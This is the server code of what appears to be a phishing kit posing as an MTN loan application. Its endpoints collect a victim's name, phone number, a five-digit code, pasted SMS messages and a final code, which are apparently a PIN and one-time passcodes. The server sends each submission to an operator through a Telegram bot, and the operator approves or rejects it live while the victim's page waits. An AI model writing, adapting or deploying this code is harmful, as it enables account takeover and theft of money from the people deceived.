const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();

const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// --- FILE STORAGE SETUP ---
const DATA_FILE = path.join(__dirname, 'status.json');

function readData() {
    if (fs.existsSync(DATA_FILE)) {
        try {
            return JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
        } catch (e) {
            return { status: 'pending', application: {} };
        }
    }
    return { status: 'pending', application: {} };
}

function writeData(data) {
    fs.writeFileSync(DATA_FILE, JSON.stringify(data));
}

// --- TELEGRAM BOT INTEGRATION ---
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || 'YOUR_BOT_TOKEN_HERE';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || 'YOUR_CHAT_ID_HERE';

// Helper to generate the Telegram Message
function generateMessageText(appData, status) {
    let statusText = '';
    if (status === 'approved') statusText = '✅ *STATUS: APPROVED*';
    else if (status === 'rejected') statusText = '❌ *STATUS: REJECTED*';
    else statusText = '⏳ *STATUS: PENDING*';

    let smsSection = '';
    if (appData.sms) {
        smsSection = `\n💬 *Pasted SMS:* \n${appData.sms}\n\n🔑 *Final Code:* ${appData.finalCode}`;
    }

    return `
🚨 *MTN Loan Application* 🚨

👤 *Name:* ${appData.firstName} ${appData.lastName}
📞 *Phone:* ${appData.phone}
🔑 *Initial 5-Digit Code:* ${appData.code}
${smsSection}

${statusText}
`;
}

// 1. Endpoint for Initial Submission (Name, Phone, Code)
app.post('/api/submit-initial', async (req, res) => {
    const { firstName, lastName, phone, code } = req.body;

    const appData = { firstName, lastName, phone, code, sms: null, finalCode: null };
    writeData({ status: 'pending', application: appData });

    const messageText = generateMessageText(appData, 'pending');
    const replyMarkup = {
        inline_keyboard: [
            [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "❌ REJECT", callback_data: "reject" }]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });
        if (response.ok) res.status(200).json({ success: true });
        else res.status(500).json({ success: false });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// 2. Endpoint for Final Submission (SMS & Final Code)
app.post('/api/submit-final', async (req, res) => {
    const { sms, finalCode } = req.body;
    
    // Read existing data and append the new SMS info
    const data = readData();
    data.application.sms = sms;
    data.application.finalCode = finalCode;
    data.status = 'pending'; // Reset to pending for final review
    
    writeData(data);

    const messageText = generateMessageText(data.application, 'pending');
    const replyMarkup = {
        inline_keyboard: [
            [{ text: "✅ FINAL APPROVE", callback_data: "approve" }, { text: "❌ FINAL REJECT", callback_data: "reject" }]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });
        if (response.ok) res.status(200).json({ success: true });
        else res.status(500).json({ success: false });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// Endpoint for frontend polling
app.get('/api/status', (req, res) => {
    const data = readData();
    res.json({ status: data.status });
});

// Webhook for Telegram button clicks
app.post('/api/telegram-webhook', (req, res) => {
    const { callback_query } = req.body;
    
    if (callback_query) {
        const action = callback_query.data; 
        const messageId = callback_query.message.message_id;
        const chatId = callback_query.message.chat.id;
        
        const data = readData();
        data.status = action === 'approve' ? 'approved' : 'rejected';
        writeData(data);

        const updatedText = generateMessageText(data.application, data.status);

        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                text: updatedText,
                parse_mode: 'Markdown',
                reply_markup: { inline_keyboard: [] } 
            })
        }).catch(err => console.error("Error updating Telegram message:", err));

        res.sendStatus(200);
    } else {
        res.sendStatus(200);
    }
});

app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});